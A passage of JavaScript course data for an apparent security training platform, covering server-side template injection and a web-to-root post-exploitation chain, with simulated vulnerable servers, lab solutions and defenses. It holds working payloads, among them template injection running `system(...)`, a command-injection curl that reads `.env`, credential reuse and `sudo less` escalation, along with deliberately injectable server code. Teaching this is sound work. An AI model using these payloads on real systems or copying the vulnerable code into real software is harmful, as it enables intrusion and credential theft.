const tpl = "Hello {{ name }}"
res.send(engine.render(tpl, { name: req.query.name }))
\`\`\`

\`\`\`python
# Flask/Jinja2: do this:
return render_template("hi.html", name=request.args["name"])   # name is data
# never this:
return render_template_string("Hello " + request.args["name"]) # name is template
\`\`\`

If you genuinely must let users supply templates (a newsletter builder, say), run them in a **[[sandbox|sandboxed]] engine** designed for untrusted input (e.g. a logic-less engine, or Jinja2's \`SandboxedEnvironment\`), and assume sandbox escapes exist, so isolate the process too. [[auto-escaping|Auto-escaping]] protects against [[xss|XSS]] in the *output*; it does nothing for SSTI, which is about the *input* being parsed as code.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the greeting-card builder',
        brief: `**CardCraft** lets you write a custom greeting. The server drops your message into a template and renders it (\`/card?name=...&msg=...\`). Confirm it is template injection, then run a command to read the flag in \`/var/www/flag.txt\`.`,
        flag: 'FLAG{templates_are_not_for_user_input}',
        hints: [
          'Put `{{7*7}}` in the message. If the card shows `49`, your input is being evaluated as a template.',
          'The engine exposes a `system(...)` helper. Try `{{ system("id") }}` in the message.',
          'Set `msg={{ system("cat /var/www/flag.txt") }}`. The command output is rendered into the card.',
        ],
        solution: `
1. Detect it. Set the message to:
\`\`\`
{{7*7}}
\`\`\`
   The card renders \`49\`, so the message is parsed as a template.
2. Escalate via the exposed helper:
\`\`\`
{{ system("id") }}        → uid=1000(www-data) ...
{{ system("cat /var/www/flag.txt") }}
\`\`\`
   The card now contains \`FLAG{templates_are_not_for_user_input}\`.
   As a URL: \`/card?msg=%7B%7B%20system(%22cat%20/var/www/flag.txt%22)%20%7D%7D\`.

**Fix:** keep the template constant and pass the message as **data** (\`render(tpl, { msg })\`), never concatenate user input into template source.`,
        scenario: {
          startUrl: 'http://10.10.0.10/',
          hosts: {
            '10.10.0.10': {
              names: ['cardcraft.lab'],
              ports: {
                80: {
                  service: 'http',
                  version: 'werkzeug/3.0',
                  http: async (req, net) => {
                    const m = net.machineFor('10.10.0.10')
                    const name = req.query.name || req.form.name || 'friend'
                    const msg = req.query.msg || req.form.msg || 'Wishing you a wonderful day!'
                    // A deliberately tiny, obviously-a-toy template engine. It does NOT
                    // eval() user input; it parses {{...}} and handles two cases only.
                    const render = async (tpl) => {
                      let out = ''
                      let last = 0
                      const re = /\{\{([\s\S]*?)\}\}/g
                      let g
                      while ((g = re.exec(tpl))) {
                        out += tpl.slice(last, g.index)
                        last = re.lastIndex
                        const expr = g[1].trim()
                        let mm
                        if ((mm = expr.match(/^(\d+)\s*([*+\-/])\s*(\d+)$/))) {
                          const a = Number(mm[1]), b = Number(mm[3])
                          out += String(mm[2] === '*' ? a * b : mm[2] === '+' ? a + b : mm[2] === '-' ? a - b : b ? Math.trunc(a / b) : 0)
                        } else if ((mm = expr.match(/^system\((['"])([\s\S]*?)\1\)$/))) {
                          out += (await Shell.runOn(m, net, 'www-data', mm[2])).replace(/\n+$/, '')
                        } else if (expr === 'name') {
                          out += name
                        } else {
                          out += ''
                        }
                      }
                      out += tpl.slice(last)
                      return out
                    }
                    const form = `<form method="GET" action="/card">
                      <label>To: <input name="name" value="${escapeHtml(name)}"></label><br>
                      <label>Message:<br><input name="msg" size="60" value="${escapeHtml(msg)}" autofocus></label><br>
                      <button>Make card</button></form>`
                    // The classic bug: user input is concatenated into the template source.
                    const tpl = `Dear {{name}},\n\n${msg}\n\nCheers,\nCardCraft`
                    const rendered = await render(tpl)
                    return page('CardCraft', form + `<h3>Your card</h3><pre>${escapeHtml(rendered)}</pre>`)
                  },
                },
              },
              machine: {
                host: 'cards01',
                users: { 'www-data': {} },
                fs: {
                  '/var/www/flag.txt': { c: 'FLAG{templates_are_not_for_user_input}\n', o: 'www-data', m: '644' },
                },
              },
            },
          },
        },
        test: {
          http: [
            { method: 'GET', url: 'http://10.10.0.10/card?msg=%7B%7B%20system(%22cat%20/var/www/flag.txt%22)%20%7D%7D' },
          ],
        },
      },
    },

    /* ─────────────────── 6. Post-exploitation: chaining to root ───────────── */
    {
      id: 'post-exploitation',
      title: 'Post-exploitation: from www-data to root',
      summary: 'One web bug is a foothold. Chaining is how a foothold becomes the whole box.',
      minutes: 35,
      body: `
## A shell as \`www-data\` is the beginning

[[rce|RCE]] through the web usually lands you as a **low-privilege [[service-account|service account]]**: [[www-data|\`www-data\`]], \`app\`, \`nginx\`. That account can read the web app and little else. Real impact comes from **chaining**: [[foothold|foothold]] → loot → lateral move → privilege escalation → root. This lab walks the full chain end to end, and reuses the Linux skills from Module 1.

## Step 1: loot the foothold

The first thing a [[web-shell|web shell]] can always read is the application itself, and apps keep their database and service credentials in config:

\`\`\`
/var/www/app/.env           DB_PASSWORD=...
config.php, settings.py, application.yml, docker-compose.yml
\`\`\`

So you injure the box with a [[command-injection|command injection]] (lesson 1) and read its config.

## Step 2: credential reuse, the attacker's best friend

People reuse passwords, and so do deployments. A database password is very often **also** a Linux user's password, an [[ssh|SSH]] password, or the admin panel password. Every secret you find, you try everywhere:

\`\`\`
su <user>            # does the DB password work for a shell user?
ssh <user>@host      # does it work over SSH?
\`\`\`

In this lab the DB password in [[dotenv|\`.env\`]] is also the SSH password of the \`deploy\` user. That turns a [[blind-injection|blind]]-ish web foothold into a real interactive shell as a human user.

## Step 3: local privilege escalation

Now you are \`deploy\`, you run the Module 1 checklist:

\`\`\`
id                               # what groups am I in?
sudo -l                          # what may I run as root, perhaps NOPASSWD?
find / -perm -4000 2>/dev/null   # which SUID binaries exist?
\`\`\`

A single over-broad \`sudo\` rule is all it takes. Here \`deploy\` may run \`/usr/bin/less\` as [[root|root]] with no password, and \`less\` can read any file as root (and spawn a shell). Straight to \`/root/flag.txt\`.

## Doing it in this lab

You have two panes: a **Browser** (the vulnerable web app on the target) and a **Terminal** (your own attack box, \`kali\`). The target host is \`10.10.0.9\`.

1. **Web RCE → read config.** From your box, hit the diagnostics endpoint (same injectable \`ping\` as lesson 1) and read the app config:
   \`\`\`
   curl 'http://10.10.0.9/?host=127.0.0.1;cat /var/www/app/.env'
   \`\`\`
   Note the \`DB_PASSWORD\`.
2. **[[credential-reuse|Credential reuse]] → SSH in.**
   \`\`\`
   ssh deploy@10.10.0.9
   \`\`\`
   Enter the DB password when prompted. You are now \`deploy\` on the target.
3. **Privesc → root.**
   \`\`\`
   sudo -l
   sudo less /root/flag.txt
   \`\`\`

## Defending against the chain

No single control stops every step, which is the point. Layer them:

- **Kill step 1 at the source:** the injection fix from lesson 1 (no shell + input [[allowlist|allowlist]]). No RCE, no chain.
- **Break credential reuse:** unique, randomly-generated secrets per service, stored in a [[secret-manager|secret manager]]. The DB password should never equal a login password. Service accounts (\`www-data\`, \`deploy\`) should have **no interactive login and no password**: [[ssh-key|SSH keys]] only, or no SSH at all.
- **[[least-privilege|Least privilege]] locally:** the web user owns nothing it does not serve, and config files holding secrets are \`600\` owned by a *different* user, so a web RCE cannot read them.
- **Tighten [[sudo|sudo]] and [[suid|SUID]]:** grant sudo for specific scripts with fixed arguments, never general tools like \`less\`, \`find\`, \`vim\`, \`awk\` (see [[gtfobins|GTFOBins]]). Audit SUID binaries.
- **Detect the [[lateral-movement|lateral move]]:** an SSH login *from* a web server to an app user is deeply abnormal. Alert on it. [[segmentation|Segment]] the network so a web box cannot SSH to its neighbours.

The attacker only needs the chain to hold once. You need every link to resist, so assume each layer will fail and make the next one catch it.
`,
      challenge: {
        type: 'terminal',
        title: 'Lab: web bug to root',
        brief: `Target \`10.10.0.9\` runs an injectable diagnostics page (as \`www-data\`) and SSH. Your attack box is the **Terminal** (\`kali\`); the vulnerable site is in the **Browser**. Chain it: use the web command injection to read the app's \`.env\`, reuse the DB password to SSH in as \`deploy\`, then escalate to root and read \`/root/flag.txt\`.`,
        flag: 'FLAG{web_bug_to_root_in_four_hops}',
        hints: [
          'From the Terminal, exploit the injectable ping like lesson 1 but with `curl`: `curl \'http://10.10.0.9/?host=127.0.0.1;cat /var/www/app/.env\'`.',
          'The `DB_PASSWORD` from `.env` is also the SSH password for the `deploy` user. `ssh deploy@10.10.0.9` and enter it.',
          'As `deploy`, run `sudo -l`. You can run `less` as root with no password: `sudo less /root/flag.txt`.',
        ],
        solution: `
A four-hop chain: web RCE → read config → reuse creds over SSH → sudo to root.

1. **Web RCE** (from the \`kali\` terminal) reads the app config as \`www-data\`:
\`\`\`
curl 'http://10.10.0.9/?host=127.0.0.1;cat /var/www/app/.env'
# ... DB_PASSWORD=Pr0d-R3dis-9f3a ...
\`\`\`
2. **Credential reuse**: that password is \`deploy\`'s SSH password:
\`\`\`
ssh deploy@10.10.0.9
# password: Pr0d-R3dis-9f3a
\`\`\`
3. **Privilege escalation**: \`deploy\` may run \`less\` as root:
\`\`\`
sudo -l                       # (root) NOPASSWD: /usr/bin/less
sudo less /root/flag.txt      # less reads the file as root
\`\`\`
\`FLAG{web_bug_to_root_in_four_hops}\`.

**Fix:** remove the injection (lesson 1), give \`deploy\`/\`www-data\` no password login, never reuse the DB password, store secrets \`600\` under a different user, and never \`sudo\` a file reader like \`less\`.`,
        scenario: {
          startUrl: 'http://10.10.0.9/',
          motd: 'kali attack box. Your tools are curl, ssh and the usual Linux commands. Type "help".\n',
          machine: {
            host: 'kali',
            ip: '10.10.0.66',
            user: 'attacker',
            users: { attacker: {} },
            fs: {
              '/home/attacker/notes.txt': 'Target: 10.10.0.9 (intranet app). Diagnostics page looks like it shells out.\n',
            },
          },
          hosts: {
            '10.10.0.9': {
              names: ['intranet.lab'],
              ports: {
                22: { service: 'ssh' },
                80: {
                  service: 'http',
                  version: 'nginx/1.24.0',
                  http: async (req, net) => {
                    const host = req.query.host || req.form.host || ''
                    const form = `<form method="GET" action="/">
                      <label>Host to ping: <input name="host" value="${escapeHtml(host)}" size="40" autofocus></label><button>Run</button></form>`
                    if (!host) return page('Intranet · Diagnostics', form + '<p>Internal network diagnostics. Staff only.</p>')
                    const m = net.machineFor('10.10.0.9')
                    const out = await Shell.runOn(m, net, 'www-data', `ping -c 1 ${host}`)
                    return page('Intranet · Diagnostics', form + `<pre>${escapeHtml(out)}</pre>`)
                  },
                },
              },
              machine: {
                host: 'intranet',
                ip: '10.10.0.9',
                users: { 'www-data': {}, deploy: { password: 'Pr0d-R3dis-9f3a' } },
                sudo: { deploy: [{ cmd: '/usr/bin/less' }] },
                fs: {
                  '/var/www/app/.env': {
                    c: 'APP_ENV=production\nDB_HOST=127.0.0.1\nDB_NAME=intranet\nDB_USER=deploy\nDB_PASSWORD=Pr0d-R3dis-9f3a\n',
                    o: 'www-data',
                    m: '644',
                  },
                  '/var/www/html/index.html': { c: '<h1>intranet</h1>\n', o: 'www-data' },
                  '/home/deploy/.bash_history': { c: 'cd /var/www/app\nnpm run migrate\nexit\n', o: 'deploy' },
                  '/root/flag.txt': { c: 'FLAG{web_bug_to_root_in_four_hops}\n', m: '600' },
                },
              },
            },
          },
        },
        test: {
          shell: [
            "curl 'http://10.10.0.9/?host=127.0.0.1;cat /var/www/app/.env'",
            'ssh deploy@10.10.0.9',
            'Pr0d-R3dis-9f3a',
            'sudo less /root/flag.txt',
          ],
        },
      },
    },
  ],
}
